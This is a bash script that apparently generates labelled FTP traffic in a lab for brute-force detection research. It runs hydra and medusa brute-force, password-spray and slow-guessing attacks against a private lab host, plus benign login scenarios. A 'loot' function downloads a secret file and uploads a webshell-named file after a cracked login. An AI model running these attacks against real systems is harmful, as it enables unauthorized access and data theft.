#!/bin/bash
# Runs one lab scenario inside a lab container (attacker or client). Usage:
#   scenario.sh <scenario> [tag]
# Attack scenarios write /out/<tag>.window with the epoch seconds of attack_start / attack_end,
# taken from the same clock that stamps the packet capture. <tag> defaults to the scenario name.
set -u
HOST=${FTP_HOST:-172.28.0.10}
TOOLS=/lab/tools
OUT=/out
name=${1:?scenario name required}
tag=${2:-$name}
window="$OUT/$tag.window"

mark() { echo "$1 $(date +%s.%N)" >> "$window"; }

# What an intruder does after a successful login: look around, steal, upload, clean up.
loot() {
    lftp -u "$1,$2" -e "ls; get secret.txt -o /tmp/loot.txt; put /tmp/loot.txt -o webshell.php; rm webshell.php; bye" \
        "$HOST" >/dev/null 2>&1
}

# $1 sessions of ordinary users; about one in five mistypes the password.
legit_loop() {
    mapfile -t accounts < <(grep -v '^admin:' "$TOOLS/accounts.txt")
    local i acct user pass
    for ((i = 0; i < $1; i++)); do
        acct=${accounts[RANDOM % ${#accounts[@]}]}
        user=${acct%%:*}
        pass=${acct#*:}
        if ((RANDOM % 5 == 0)); then pass="${pass}x"; fi
        lftp -u "$user,$pass" -e "set net:max-retries 1; ls; bye" "$HOST" >/dev/null 2>&1
        sleep $((2 + RANDOM % 7))
    done
}

case "$name" in
    hydra_miss)  # fast brute force, the password is not in the wordlist
        : > "$window"; mark attack_start
        hydra -L "$TOOLS/users.txt" -P "$TOOLS/passwords_miss.txt" -t 16 -I -o "$OUT/$tag.hydra.txt" "ftp://$HOST"
        mark attack_end ;;
    hydra_hit)  # stops at the first hit (-f), then logs in and loots
        : > "$window"; mark attack_start
        hydra -L "$TOOLS/users.txt" -P "$TOOLS/passwords_hit.txt" -t 16 -f -I -o "$OUT/$tag.hydra.txt" "ftp://$HOST"
        line=$(grep -m1 'login:' "$OUT/$tag.hydra.txt" || true)
        user=$(sed -n 's/.*login: \([^ ]*\) .*/\1/p' <<<"$line")
        pass=$(sed -n 's/.*password: \(.*\)$/\1/p' <<<"$line")
        if [ -n "$user" ]; then loot "$user" "$pass"; else echo "hydra found nothing" >&2; fi
        mark attack_end ;;
    medusa_miss)
        : > "$window"; mark attack_start
        medusa -h "$HOST" -U "$TOOLS/users.txt" -P "$TOOLS/passwords_miss.txt" -M ftp -t 4 -O "$OUT/$tag.medusa.txt"
        mark attack_end ;;
    spray)  # one password against 40 usernames
        : > "$window"; mark attack_start
        hydra -L "$TOOLS/spray-users.txt" -p 'Winter2024!' -t 4 -I "ftp://$HOST"
        mark attack_end ;;
    slow)  # one attempt per ~40 s (about 10 minutes)
        : > "$window"; mark attack_start
        hydra -l admin -P "$TOOLS/passwords_slow.txt" -t 1 -c 40 -I "ftp://$HOST"
        mark attack_end ;;
    legit_office)
        legit_loop "${LEGIT_SESSIONS:-25}" ;;
    noisy_cron)  # broken job: the same stale password every ~2 s, then fixed
        for _ in $(seq 30); do
            lftp -u "alice,OldPassw0rd" -e "set net:max-retries 1; ls; bye" "$HOST" >/dev/null 2>&1
            sleep 2
        done
        # the closing login is only the end of the story, its result does not matter for the labels
        lftp -u "alice,Alice#2024x" -e "ls; bye" "$HOST" >/dev/null 2>&1 || echo "final login failed" >&2 ;;
    *)
        echo "unknown scenario: $name" >&2
        exit 2 ;;
esac
